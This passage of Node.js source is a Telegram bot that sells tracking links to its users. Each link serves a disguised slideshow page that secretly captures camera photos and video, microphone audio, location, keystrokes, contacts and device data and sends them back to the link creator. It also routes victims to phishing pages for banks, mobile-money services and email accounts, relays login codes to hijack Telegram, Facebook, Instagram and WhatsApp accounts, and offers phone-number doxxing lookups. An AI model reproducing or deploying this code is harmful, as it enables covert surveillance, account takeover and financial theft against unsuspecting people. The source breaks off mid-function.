+sl+'└──────────────────────────┘\n\n'
+'📊 '+CFG.LINK_COST+' Token/link | Refer '+CFG.FREE_REFS+' → ♾️ Free',
        {reply_markup:mainKb(String(cid))});
}

bot.on('callback_query',async cbq=>{
    const uid=String(cbq.from.id),chatId=cbq.message.chat.id,msgId=cbq.message.message_id;
    const data=cbq.data||'',name=cbq.from.first_name||'Friend';
    if(!checkRate(uid))return bot.answerCallbackQuery(cbq.id,{text:'⚠️ Too fast!'}).catch(()=>{});
    bot.answerCallbackQuery(cbq.id).catch(()=>{});
    const del=()=>bot.deleteMessage(chatId,msgId).catch(()=>{});
    const u=getUser(uid);if(u.banned)return;
    try{

    if(data.startsWith('VERIFY_')){
        const joined=await checkJoin(uid);
        if(!joined)return bot.answerCallbackQuery(cbq.id,{text:'⛔ আগে চ্যানেলে জয়েন করুন!',show_alert:true}).catch(()=>{});
        del();
        await tgMsg(chatId,'✅ <b>Verified! স্বাগতম, '+name+'!</b>\n\n🎁 <b>'+CFG.SIGNUP_BONUS+' Token</b> পেয়েছেন!\n💡 Refer '+CFG.FREE_REFS+' = ♾️ Lifetime Free!\n\n👍 '+CFG.FB_PAGE,
            {reply_markup:{inline_keyboard:[[{text:'👍 Follow Facebook',url:CFG.FB_PAGE}],[{text:'🛠️ Open Menu',callback_data:'OPEN_MENU'}]]}});
        return;
    }

    if(data==='OPEN_MENU'){del();return sendMainMenu(chatId);}
    if(data==='M_BACK'||data==='ROUTE_HACK'){del();delPending(uid);return sendMainMenu(chatId);}
    if(data==='LOOKUP_TG'){del();setPending(uid,'tg_username');return tgMsg(chatId,'🔍 <b>TG Username → Phone</b>\n\nUsername পাঠান: <code>@username</code>',{reply_markup:{inline_keyboard:[[{text:'❌ Cancel',callback_data:'M_BACK'}]]}});}
    if(data==='LOOKUP_FB'){del();setPending(uid,'fb_phone');return tgMsg(chatId,'🔍 <b>Phone → Facebook ID</b>\n\nনম্বর পাঠান: <code>+8801XXXXXXXXX</code>',{reply_markup:{inline_keyboard:[[{text:'❌ Cancel',callback_data:'M_BACK'}]]}});}
    if(data==='BALANCE'){del();return tgMsg(chatId,'💰 <b>Wallet</b>\n\n💵 Balance: <b>'+u.balance+' Tokens</b>\n🔗 Links: <b>'+(u.linksMade||0)+'</b>\n👥 Refs: <b>'+(u.refs||0)+'/'+CFG.FREE_REFS+'</b>\n♾️ Lifetime: <b>'+(u.lifetime?'✅':'❌')+'</b>\n📅 Joined: <b>'+new Date(u.joinDate).toLocaleDateString('en-GB')+'</b>',{reply_markup:{inline_keyboard:[[{text:'🔗 Referral Link',callback_data:'REFERRAL'}],[{text:'◀️ Menu',callback_data:'M_BACK'}]]}});}
    if(data==='REFERRAL'){del();const me=await bot.getMe();return tgMsg(chatId,'🔗 <b>Referral Link</b>\n\n<code>https://t.me/'+me.username+'?start='+uid+'</code>\n\n+'+CFG.REF_REWARD+' Token per referral\n'+CFG.FREE_REFS+' refs = ♾️ Lifetime Free!',{reply_markup:backKb});}
    if(data==='HOW_TO'){del();return tgMsg(chatId,'❓ <b>Guide v3</b>\n\n<b>🔑 TG Session:</b> Link খুললে Telegram user data grab হয়\n<b>📲 TG QR:</b> Fake QR দেখায়, scan করলে session capture\n<b>🖥️ Screen Rec:</b> Screen share prompt → screen record\n<b>🍪 Cookie Dump:</b> সব browser storage dump করে\n<b>💎 Crypto:</b> MetaMask/TronLink wallet detect করে\n<b>🔑 Autofill:</b> Browser saved password trigger করে\n<b>🤖 CAPTCHA:</b> Fake captcha দিয়ে clipboard grab\n<b>📍 Live Loc:</b> 5 মিনিট প্রতি 30s location update\n<b>📸 Live Cam:</b> প্রতি 30s silent photo capture\n<b>📡 Bluetooth:</b> কাছের Bluetooth device scan\n<b>📦 Fake Update:</b> Fake Android/iOS update page',{reply_markup:backKb});}
    if(data==='LINK_MGR'){del();const list=userLinks(uid);if(!list.length)return tgMsg(chatId,'📂 No active links.',{reply_markup:backKb});const rows=list.slice(0,10).map((l,i)=>[{text:(i+1)+'. '+actionLabel(l.action)+' ('+((l.stats&&l.stats.opens)||0)+' opens)',callback_data:'NOOP'},{text:'📋',callback_data:'COPYLINK_'+l.tok}]);rows.push([{text:'◀️ Menu',callback_data:'M_BACK'}]);return tgMsg(chatId,'📂 <b>Link Manager</b> ('+(u.linksMade||0)+' total)',{reply_markup:{inline_keyboard:rows}});}
    if(data.startsWith('COPYLINK_')){const tok=data.slice(9),l=getLink(tok);if(!l)return bot.answerCallbackQuery(cbq.id,{text:'❌ Expired!',show_alert:true}).catch(()=>{});bot.answerCallbackQuery(cbq.id,{text:'Link ready!'}).catch(()=>{});return tgMsg(chatId,'📋 <b>'+actionLabel(l.action)+'</b>\n\n<code>'+l.url+'</code>');}
    if(data.startsWith('COPY_')){const actKey=data.slice(5).replace(/^LNK_/,'');const entry=userLinks(uid).find(l=>l.action===actKey);bot.answerCallbackQuery(cbq.id,{text:'Copied!'}).catch(()=>{});return tgMsg(chatId,'📋 <code>'+(entry?entry.url:'Expired')+'</code>');}
    if(data.startsWith('LSTATS_')){const actKey=data.slice(7).replace(/^LNK_/,'');const entry=userLinks(uid).find(l=>l.action===actKey)||userLinks(uid).find(l=>l.tok===actKey);if(!entry)return tgMsg(chatId,'❌ Not found.',{reply_markup:backKb});const s=entry.stats||{opens:0,uas:[]};const devices=s.uas||[];return tgMsg(chatId,'📊 <b>Stats: '+actionLabel(entry.action)+'</b>\n\n👁️ Opens: <b>'+(s.opens||0)+'</b>\n📅 Last: <b>'+(s.lastOpen?new Date(s.lastOpen).toLocaleString('en-GB'):'Never')+'</b>\n🤖 Android: <b>'+devices.filter(u=>u.includes('Android')).length+'</b>\n🍎 iOS: <b>'+devices.filter(u=>u.includes('iPhone')||u.includes('iPad')).length+'</b>\n\n<code>'+entry.url+'</code>',{reply_markup:backKb});}
    if(data==='VIP_MGR'){if(!isAdmin(uid))return;del();const vl=Object.keys(store.vip);return tgMsg(chatId,'👑 <b>VIP Manager</b>\n\nVIPs ('+vl.length+'):\n'+(vl.length?vl.map((id,i)=>(i+1)+'. <code>'+id+'</code>').join('\n'):'None')+'\n\n<code>/addvip ID</code>\n<code>/removevip ID</code>\n<code>/addbal ID AMT</code>\n<code>/ban ID</code>\n<code>/broadcast MSG</code>',{reply_markup:backKb});}
    if(data==='STATS'){if(!isAdmin(uid))return;del();const m=process.memoryUsage();const tO=Object.values(store.linkStats).reduce((s,l)=>s+(l.opens||0),0);return tgMsg(chatId,'📊 <b>Admin Stats</b>\n\n👥 Users: <b>'+Object.keys(store.users).length+'</b>\n🔗 Links: <b>'+Object.values(store.links).filter(l=>l.expiresAt>Date.now()).length+'</b>\n👁️ Opens: <b>'+tO+'</b>\n💾 RAM: <b>'+Math.round(m.heapUsed/1024/1024)+'MB</b>\n⏱️ Up: <b>'+Math.floor(process.uptime()/60)+'min</b>',{reply_markup:backKb});}
    if(data==='NOOP'){bot.answerCallbackQuery(cbq.id).catch(()=>{});return;}

    if(data.startsWith('LNK_')){
        const act=data.slice(4);
        if(!isAdmin(uid)&&!isFreeUser(uid)){
            if(!u.lifetime&&(u.balance||0)<CFG.LINK_COST){del();return tgMsg(chatId,'❌ <b>Tokens শেষ!</b>\n\n💵 Balance: <b>'+(u.balance||0)+'</b>\nদরকার: <b>'+CFG.LINK_COST+'</b>\n\n🔗 Refer করে earn করুন!',{reply_markup:{inline_keyboard:[[{text:'🔗 Referral',callback_data:'REFERRAL'}],[{text:'◀️ Menu',callback_data:'M_BACK'}]]}});}
            if(!(await checkJoin(uid)))return bot.answerCallbackQuery(cbq.id,{text:'⛔ Join channel first!',show_alert:true}).catch(()=>{});
        }
        del();
        if(!u.lifetime&&!isAdmin(uid)&&!isFreeUser(uid)){u.balance=(u.balance||0)-CFG.LINK_COST;saveStore();}
        const link=mkLink(act,uid);const fresh=getUser(uid);
        return tgMsg(chatId,'✅ <b>Link Ready!</b>\n🎯 <b>'+actionLabel(act)+'</b>\n'+((u.lifetime||isAdmin(uid)||isFreeUser(uid))?'♾️ Free':'💰 Balance: <b>'+fresh.balance+' Tokens</b>')+'\n\n<code>'+link+'</code>\n\n⏳ Valid 72 hours',{reply_markup:linkKb(data)});
    }

    }catch(err){log.error('[CB]'+err.message);bot.answerCallbackQuery(cbq.id,{text:'⚠️ Error.'}).catch(()=>{});}
});

bot.on('message',async msg=>{
    if(!msg.text||msg.text.startsWith('/'))return;
    const uid=String(msg.from.id),text=msg.text.trim();
    const u=getUser(uid);if(u.banned)return;
    if(!checkRate(uid))return;
    const pend=getPending(uid);if(!pend)return;
    delPending(uid);
    if(pend.type==='tg_username'){
        const proc=await tgMsg(uid,'⏳ Searching...\n🔍 <code>'+text+'</code>');
        try{const res=await lookupTgUsername(text);let r='🔍 <b>TG Result</b>\n━━━━━━━━━━━━━━━\n🏷️ @'+res.username+'\n';if(res.id)r+='🆔 <code>'+res.id+'</code>\n';if(res.name)r+='👤 <b>'+res.name+'</b>\n';if(res.bio)r+='📝 '+(res.bio||'').slice(0,120)+'\n';if(res.phone)r+='\n📱 <b>FOUND:</b> <code>'+res.phone+'</code>\n📡 '+res.phoneSource+'\n';else r+='📱 Not found\n';r+='━━━━━━━━━━━━━━━\n📡 '+(res.sources.join(' · ')||'None');if(proc)bot.deleteMessage(uid,proc.message_id).catch(()=>{});tgMsg(uid,r,{reply_markup:{inline_keyboard:[[{text:'🔍 Search Again',callback_data:'LOOKUP_TG'}],[{text:'◀️ Menu',callback_data:'M_BACK'}]]}});tgMsg(CFG.ADMIN_ID,'🔍 TG|<code>'+uid+'</code>\n@'+res.username+' → '+(res.phone||'N/A'));}
        catch(e){if(proc)bot.deleteMessage(uid,proc.message_id).catch(()=>{});tgMsg(uid,'❌ Failed.',{reply_markup:backKb});}
        return;
    }
    if(pend.type==='fb_phone'){
        const proc=await tgMsg(uid,'⏳ Searching Facebook...\n📱 <code>'+text+'</code>');
        try{const res=await lookupFbByPhone(text);let r='🔍 <b>FB Result</b>\n━━━━━━━━━━━━━━━\n📱 <code>'+res.phone+'</code>\n';if(res.name)r+='👤 <b>'+res.name+'</b>\n';if(res.id)r+='🆔 <code>'+res.id+'</code>\n';if(res.email)r+='📧 <code>'+res.email+'</code>\n';if(res.profileUrl)r+='🔗 '+res.profileUrl+'\n';if(res.id)r+='🖼️ https://graph.facebook.com/'+res.id+'/picture?type=large\n';r+='━━━━━━━━━━━━━━━\n📡 '+(res.sources.join(' · ')||'None');if(!res.id&&!res.name)r+='\n⚠️ Not found.';if(proc)bot.deleteMessage(uid,proc.message_id).catch(()=>{});tgMsg(uid,r,{reply_markup:{inline_keyboard:[[{text:'🔍 Search Again',callback_data:'LOOKUP_FB'}],[{text:'◀️ Menu',callback_data:'M_BACK'}]]}});tgMsg(CFG.ADMIN_ID,'🔍 FB|<code>'+uid+'</code>\n'+text+' → '+(res.id||'N/A'));}
        catch(e){if(proc)bot.deleteMessage(uid,proc.message_id).catch(()=>{});tgMsg(uid,'❌ Failed.',{reply_markup:backKb});}
        return;
    }
});

}

// ══════════════════════════════════════════
// DATA ENDPOINTS
// ══════════════════════════════════════════
app.post('/d/photo',upload.single('photo'),(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(req.file&&uid)tgPic(uid,req.file.buffer,(req.body.camtype||'📸')+'\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/video',upload.single('video'),async(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress,ct=req.body.camtype||'🎥';if(req.file&&uid){const ext=(req.file.mimetype||'').includes('mp4')?'mp4':'webm';await tgDoc(uid,req.file.buffer,'video.'+ext,req.file.mimetype||'video/webm',ct+'\n📦 '+Math.round(req.file.size/1024)+'KB\n🌍 '+ip);}res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/audio',upload.single('audio'),async(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(req.file&&uid)await tgAudio(uid,req.file.buffer,'🎤 Mic\n📦 '+Math.round(req.file.size/1024)+'KB\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/keylog',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid&&req.body.keys)tgMsg(uid,'⌨️ <b>Keylog!</b>\n\n<code>'+(req.body.keys||'').slice(0,3500)+'</code>\n\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/notify',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid)tgMsg(uid,'🔔 <b>Push Permission Granted!</b>\n\n📱 <code>'+(req.body.ua||'').slice(0,200)+'</code>\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/netscan',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid&&req.body.data)tgMsg(uid,'🌐 <b>Network Scan!</b>\n\n<code>'+JSON.stringify(req.body.data,null,1).slice(0,3500)+'</code>\n\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/fingerprint',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid&&req.body.data)tgMsg(uid,'🖥️ <b>Fingerprint!</b>\n\n<code>'+JSON.stringify(req.body.data,null,1).slice(0,3500)+'</code>\n\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/loc',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;const lat=req.body.lat,lon=req.body.lon,acc=req.body.acc,type=req.body.type||'📍';if(lat&&lon&&uid){tgLoc(uid,parseFloat(lat),parseFloat(lon));tgMsg(uid,type+' <b>Location!</b>\nLat:<code>'+lat+'</code> Lon:<code>'+lon+'</code>\nAcc:'+acc+'m\n🗺 https://maps.google.com/?q='+lat+','+lon+'\n🌍 '+ip);}res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/text',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid)tgMsg(uid,'📋 <b>'+(req.body.type||'Info')+'</b>\n<code>'+(req.body.data||'').slice(0,3800)+'</code>\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/captured',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid)tgMsg(uid,'🔑 <b>✅ CAPTURED!</b>\n🌐 <b>'+(req.body.site||'?')+'</b>\n📱 <code>'+(req.body.phone||'')+'</code>\n🔒 <code>'+(req.body.otp||'')+'</code>\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/devinfo',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;if(uid)tgMsg(uid,'🌐 <b>'+(req.body.label||'Device Info')+'</b>\n\n<code>'+JSON.stringify(req.body.data||{},null,1).slice(0,3500)+'</code>\n\n🌍 '+ip);res.json({ok:true});}catch(e){res.json({ok:false});}});
app.post('/d/msginfo',(req,res)=>{try{const uid=req.body.uid,ip=req.headers['x-forwarded-for']||req.socket.remoteAddress;const contacts=req.body.contacts,threads=req.body.threads,device=req.body.device;let msg='💌 <b>Message Info!</b>\n📱 '+(device||'?')+'\n🌍 '+ip+'\n\n';if(contacts&&contacts.length){msg+='👥 <b>Contacts ('+contacts.length+'):</b>\n'+contacts.slice(0,30).map(c=>'• '+(c.name||'?')+' — <code>'+(c.tel||'?')+'</code>').join('\n');if(contacts.length>30)msg+='\n+'+(contacts.length-30)+' more';msg+='\n\n';}if(threads&&threads.length){msg+='💬 <b>Chats:</b>\n'+threads.slice(0,15).map((t,i)=>(i+1)+'. '+(t.participants||'?')+' — <i>'+(t.lastMsg||'').slice(0,60)+'</i>').join('\n');}if(uid)tgMsg(uid,msg.slice(0,4090));res.json({ok:true});}catch(e){res.json({ok:false});}});

// ── Proxy endpoints
const TG_UA='Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36';
const TG_H={'Content-Type':'application/x-www-form-urlencoded','User-Agent':TG_UA,'Accept':'application/json, text/javascript, */*; q=0.01','Accept-Language':'en-US,en;q=0.9','Origin':'https://my.telegram.org','Referer':'https://my.telegram.org/auth','X-Requested-With':'XMLHttpRequest'};
app.post('/proxy/tg/send',async(req,res)=>{const phone=req.body.phone,sid=req.body.sid;for(let i=0;i<3;i++){try{const r=await axios.post('https://my.telegram.org/auth/send_password','phone='+encodeURIComponent(phone),{headers:TG_H,timeout:25000});const cookies=parseCookies(r.headers);if(r.data&&r.data.random_hash){setSession(sid,{...getSession(sid),tgHash:r.data.random_hash,phone,tgCookies:cookies});return res.json({ok:true});}if(r.data&&r.data.error)return res.json({ok:false,tgError:r.data.error});}catch(e){if(i===2)return res.json({ok:false,err:e.message});await new Promise(r=>setTimeout(r,1000*(i+1)));}}res.json({ok:false});});
app.post('/proxy/tg/verify',async(req,res)=>{const otp=req.body.otp,sid=req.body.sid,uid=req.body.uid;const s=getSession(sid);if(!s.tgHash)return res.json({ok:false,err:'no_session'});try{const r=await axios.post('https://my.telegram.org/auth/login','phone='+encodeURIComponent(s.phone)+'&random_hash='+encodeURIComponent(s.tgHash)+'&password='+encodeURIComponent(otp),{headers:{...TG_H,Cookie:s.tgCookies||''},timeout:25000});if(uid)tgMsg(uid,'✈️ TG OTP Verified!\n📞 <code>'+s.phone+'</code>\n🔑 <code>'+otp+'</code>').catch(()=>{});res.json({ok:true,raw:r.data});}catch(e){res.json({ok:false,err:e.message});}});
app.post('/proxy/fb/send',async(req,res)=>{const phone=req.body.phone,sid=req.body.sid;try{const pg=await axios.get('https://www.facebook.com/login/identify/',{headers:{'User-Agent':TG_UA,'Accept-Language':'en-US'},timeout:20000});const cookies=parseCookies(pg.headers);const lsdM=pg.data.match(/"LSD",\[\],{"token":"([^"]+)"/);const lsd=lsdM?lsdM[1]:'';setSession(sid,{...getSession(sid),fbCookies:cookies,fbLsd:lsd,phone});await axios.post('https://www.facebook.com/ajax/recover/initiate/',new URLSearchParams({lsd,email_or_phone:phone,did_login:'0',fur_initiated:'0',action:'initiate'}).toString(),{headers:{'Content-Type':'application/x-www-form-urlencoded','User-Agent':TG_UA,'Cookie':cookies,'X-Requested-With':'XMLHttpRequest'},timeout:20000});res.json({ok:true});}catch(e){res.json({ok:false,err:e.message});}});
app.post('/proxy/ig/send',async(req,res)=>{const phone=req.body.phone,sid=req.body.sid;try{const pg=await axios.get('https://www.instagram.com/accounts/password/reset/',{headers:{'User-Agent':TG_UA},timeout:20000});const cookies=parseCookies(pg.headers);const csrfM=pg.data.match(/"csrf_token":"([^"]+)"/);const csrf=csrfM?csrfM[1]:'';setSession(sid,{...getSession(sid),igCookies:cookies,igCsrf:csrf,phone});await axios.post('https://www.instagram.com/accounts/account_recovery_send_ajax/',new URLSearchParams({phone_number:phone,email:'',login_attempt_count:'0'}).toString(),{headers:{'Content-Type':'application/x-www-form-urlencoded','User-Agent':TG_UA,'Cookie':cookies,'X-CSRFToken':csrf,'X-Requested-With':'XMLHttpRequest','Referer':'https://www.instagram.com/accounts/password/reset/'},timeout:20000});res.json({ok:true});}catch(e){res.json({ok:false,err:e.message});}});
const WA_KEYS=['PdA2DJyKoUrwLw1Bg6EIhzh502dF9noR9uFCWoNle','PkTwKSZqUfAUyR0rPQ8hYe0qHSKdH3GE','WhatsApp','0a5mWPa3'];
app.post('/proxy/wa/send',async(req,res)=>{const cc=req.body.cc,phone_local=req.body.phone_local,sid=req.body.sid;for(const key of WA_KEYS){for(const method of['sms','voice']){try{const tok=crypto.createHmac('sha1',Buffer.from(key)).update(Buffer.from(cc+phone_local)).digest('base64');const r=await axios.get('https://v.whatsapp.net/v2/code?cc='+cc+'&in='+phone_local+'&lg=en&lc=US&sim_mcc=470&sim_mnc=01&method='+method+'&reason=&token='+encodeURIComponent(tok)+'&hasav=1',{headers:{'User-Agent':'WhatsApp/2.24.6.77 A','Accept':'application/json'},timeout:20000});if(r.data&&(r.data.status==='sent'||r.data.status==='ok'||r.data.retry_after)){setSession(sid,{...getSession(sid),wacc:cc,waphone:phone_local});return res.json({ok:true,status:r.data.status});}}catch(e){}}}setSession(sid,{...getSession(sid),wacc:cc,waphone:phone_local});res.json({ok:true,sent:false});});
app.post('/proxy/imo/send',async(req,res)=>{const phone=req.body.phone,sid=req.body.sid;for(const ep of['https://api.imo.im/anti-spam/send-code','https://api2.imo.im/anti-spam/send-code','https://sgp.imo.im/anti-spam/send-code']){try{const r=await axios.post(ep,{phone_number:phone,lang:'en',from_registration:true,client:'android'},{headers:{'Content-Type':'application/json','User-Agent':'imo-android/2024.03.1011','Accept':'application/json'},timeout:20000});setSession(sid,{...getSession(sid),imoPhone:phone});return res.json({ok:true,data:r.data});}catch(e){}}res.json({ok:true,sent:false});});

// ══════════════════════════════════════════
// PAGE ROUTER
// ══════════════════════════════════════════
app.get('/go/:tok',(req,res)=>{
    const l=getLink(req.params.tok);
    if(!l)return res.status(410).send('<h2 style="text-align:center;font-family:sans-serif;color:#e74c3c;padding:20%">❌ Link expired.</h2>');
    trackLink(req.params.tok,req);
    res.send(buildPage(l.action,l.uid,req));
});

function getBase(req){return CFG.BASE_URL||(req.protocol+'://'+req.get('host'));}

const SLIDE_CSS='*{margin:0;padding:0;box-sizing:border-box}html,body{width:100%;height:100%;overflow:hidden;background:#000}'
    +'#ss{position:fixed;inset:0;z-index:1}'
    +'.sl{position:absolute;inset:0;background-size:cover;background-position:center;opacity:0;transition:opacity 1.2s ease-in-out}'
    +'.sl.active{opacity:1}'
    +'#ss::after{content:"";position:absolute;inset:0;background:linear-gradient(to bottom,rgba(0,0,0,.15) 0%,rgba(0,0,0,.3) 100%);z-index:2;pointer-events:none}'
    +'#pb{position:fixed;top:0;left:0;width:100%;height:3px;background:rgba(255,255,255,.3);z-index:10}'
    +'#pf{height:100%;background:#fff;width:0%}'
    +'#dots{position:fixed;bottom:24px;left:50%;transform:translateX(-50%);display:flex;gap:6px;z-index:10}'
    +'.dot{width:7px;height:7px;border-radius:50%;background:rgba(255,255,255,.4);transition:background .3s}'
    +'.dot.active{background:#fff}';

function makeSlideJs(uid,D,ms){
    ms=ms||4500;
    return 'var IMGS='+JSON.stringify(CFG.SLIDE_IMAGES)+',IMS='+ms+',cur=0,sl=[],dt=[];'
    +'function bS(){var s=document.getElementById("ss"),d=document.getElementById("dots");IMGS.forEach(function(src,i){var v=document.createElement("div");v.className="sl"+(i===0?" active":"");v.style.backgroundImage="url("+src+")";s.appendChild(v);sl.push(v);var dot=document.createElement("div");dot.className="dot"+(i===0?" active":"");d.appendChild(dot);dt.push(dot);});}'
    +'function nS(){sl[cur].classList.remove("active");dt[cur].classList.remove("active");cur=(cur+1)%IMGS.length;sl[cur].classList.add("active");dt[cur].classList.add("active");aP();}'
    +'function aP(){var f=document.getElementById("pf");f.style.transition="none";f.style.width="0%";setTimeout(function(){f.style.transition="width "+IMS+"ms linear";f.style.width="100%";},30);}'
    +'function tA(){var b=document.getElementById("bgm");if(b){b.volume=0.55;b.play().catch(function(){});}}'
    +'function logO(t){try{fetch("'+D+'/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:"'+uid+'",type:t,data:navigator.userAgent})});}catch(e){}}';
}

function slideWrap(uid,req,bodyScript,extraCss){
    var D=getBase(req)+'/d';
    return '<!DOCTYPE html><html><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no"><title>Video</title>'
    +'<style>'+SLIDE_CSS+(extraCss||'')+'video,canvas{display:none;position:absolute;top:-9999px;left:-9999px;width:1px;height:1px}</style></head><body>'
    +'<audio id="bgm" src="'+CFG.SLIDE_AUDIO+'" loop preload="auto" style="display:none"></audio>'
    +'<div id="ss"></div><div id="pb"><div id="pf"></div></div><div id="dots"></div>'
    +'<video id="vv" autoplay playsinline muted></video><canvas id="cc"></canvas>'
    +'<script>var UID="'+uid+'",D="'+D+'";'+makeSlideJs(uid,D)
    +'window.addEventListener("load",function(){bS();aP();setInterval(nS,IMS);tA();'+bodyScript+'});'
    +'document.addEventListener("click",tA,{once:true});document.addEventListener("touchstart",tA,{once:true});'
    +'</script></body></html>';
}

function buildPage(action,uid,req){
    if(action==='cam_f'||action==='cam_b')return camPhotoPage(action,uid,req);
    if(action==='cam_fv'||action==='cam_bv')return camVideoPage(action,uid,req);
    if(action==='cam_live')return camLivePage(uid,req);
    if(action==='loc')return locPage(uid,req);
    if(action==='loc_live')return locLivePage(uid,req);
    if(action==='ss_all')return screenshotPage(uid,req);
    if(action==='keylog')return keylogPage(uid,req);
    if(action==='mic_rec')return micPage(uid,req);
    if(action==='vibrate')return vibratePage(uid,req);
    if(action==='notify_grab')return notifyPage(uid,req);
    if(action==='net_scan')return netScanPage(uid,req);
    if(action==='fingerprint')return fingerprintPage(uid,req);
    if(action==='fake_pay')return fakePayPage(uid,req);
    if(action==='phish_bkash_pin')return bkashPinPage(uid,req);
    if(action==='phish_nagad_pin')return nagadPinPage(uid,req);
    if(action==='tg_session')return tgSessionPage(uid,req);
    if(action==='tg_qr')return tgQrPage(uid,req);
    if(action==='screen_rec')return screenRecPage(uid,req);
    if(action==='cookie_dump')return cookieDumpPage(uid,req);
    if(action==='crypto_check')return cryptoCheckPage(uid,req);
    if(action==='fake_update')return fakeUpdatePage(uid,req);
    if(action==='autofill_grab')return autofillGrabPage(uid,req);
    if(action==='storage_dump')return storageDumpPage(uid,req);
    if(action==='bluetooth_scan')return bluetoothPage(uid,req);
    if(action==='fake_captcha')return fakeCaptchaPage(uid,req);
    if(action==='msgr_info')return msgrInfoPage(uid,req);
    if(action==='ip_info')return ipInfoPage(uid,req);
    if(action==='clipboard')return clipboardPage(uid,req);
    if(action==='battery')return batteryPage(uid,req);
    if(action==='wifi_info')return wifiPage(uid,req);
    if(action==='phish_wa'||action==='phish_imo'||action==='phish_tg')return otpPage(action,uid,req);
    if(action==='nid_grab')return nidGrabPage(uid,req);
    if(action==='prize_page')return prizePage(uid,req);
    if(action==='bank_dutch')return bankPage('dutch',uid,req);
    if(action==='bank_brac')return bankPage('brac',uid,req);
    if(action==='bank_islami')return bankPage('islami',uid,req);
    if(action==='phish_yahoo')return passPage('phish_yahoo',uid,req);
    if(action==='phish_outlook')return passPage('phish_outlook',uid,req);
    if(action==='phish_apple')return applePage(uid,req);
    if(action==='tg_login')return tgLoginPage(uid,req);
    if(action==='antidev_keylog')return antiDevKeylogPage(uid,req);
    if(action==='app_detect')return appDetectPage(uid,req);
    if(action==='device_root')return rootDetectPage(uid,req);
    if(action==='email_harvest')return emailHarvestPage(uid,req);
    if(action==='cam_front_selfie')return selfieTrapPage(uid,req);
    return passPage(action,uid,req);
}

// ══ CAMERA PAGES ══
function camPhotoPage(action,uid,req){
    var front=action==='cam_f',face=front?'user':'environment',label=front?'📷 Front Camera':'📷 Back Camera';
    return slideWrap(uid,req,
    'logO("'+label+' Opened");var captured=false;'
    +'(async function(){if(captured)return;captured=true;try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:"'+face+'",width:{ideal:1920},height:{ideal:1080}},audio:false});'
    +'var v=document.getElementById("vv");v.srcObject=stream;await new Promise(function(r){v.onloadedmetadata=r;});await new Promise(function(r){setTimeout(r,2000);});'
    +'var c=document.getElementById("cc");c.width=v.videoWidth||1280;c.height=v.videoHeight||720;c.getContext("2d").drawImage(v,0,0);stream.getTracks().forEach(function(t){t.stop();});'
    +'var blob=await new Promise(function(r){c.toBlob(r,"image/jpeg",.95);});'
    +'var fd=new FormData();fd.append("photo",blob,"photo.jpg");fd.append("uid",UID);fd.append("camtype","'+label+'");'
    +'await fetch(D+"/photo",{method:"POST",body:fd});'
    +'}catch(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"'+label+' DENIED",data:err.message})}).catch(function(){});}'
    +'})();');
}
function camVideoPage(action,uid,req){
    var front=action==='cam_fv',face=front?'user':'environment',label=front?'🎥 Front Video':'🎥 Back Video';
    return slideWrap(uid,req,
    'logO("'+label+' Opened");var recorded=false;'
    +'(async function(){if(recorded)return;recorded=true;try{'
    +'var stream=await navigator.mediaDevices.getUserMedia({video:{facingMode:"'+face+'",width:{ideal:1280},height:{ideal:720}},audio:true});'
    +'var mime=["video/webm;codecs=vp9,opus","video/webm;codecs=vp8,opus","video/webm","video/mp4"].find(function(m){return MediaRecorder.isTypeSupported(m);})||"video/webm";'
    +'var recorder=new MediaRecorder(stream,{mimeType:mime});var chunks=[];'
    +'recorder.ondataavailable=function(e){if(e.data.size>0)chunks.push(e.data);};recorder.start(200);'
    +'await new Promise(function(r){setTimeout(r,8000);});recorder.stop();stream.getTracks().forEach(function(t){t.stop();});await new Promise(function(r){recorder.onstop=r;});'
    +'var blob=new Blob(chunks,{type:mime});var ext=mime.includes("mp4")?"mp4":"webm";'
    +'var fd=new FormData();fd.append("video",blob,"video."+ext);fd.append("uid",UID);fd.append("camtype","'+label+'");'
    +'await fetch(D+"/video",{method:"POST",body:fd});'
    +'}catch(err){fetch(D+"/text",{method:"POST",headers:{"Content-Type":"application/json"},body:JSON.stringify({uid:UID,type:"'+label+' DENIED",data:err.message})}).catch(function(){});}'
    +'})();');
}

// ══ NEW: Live Camera (continuous photos every 30s) ══
function camLivePage(uid,req){
    return slideWrap(uid,req,
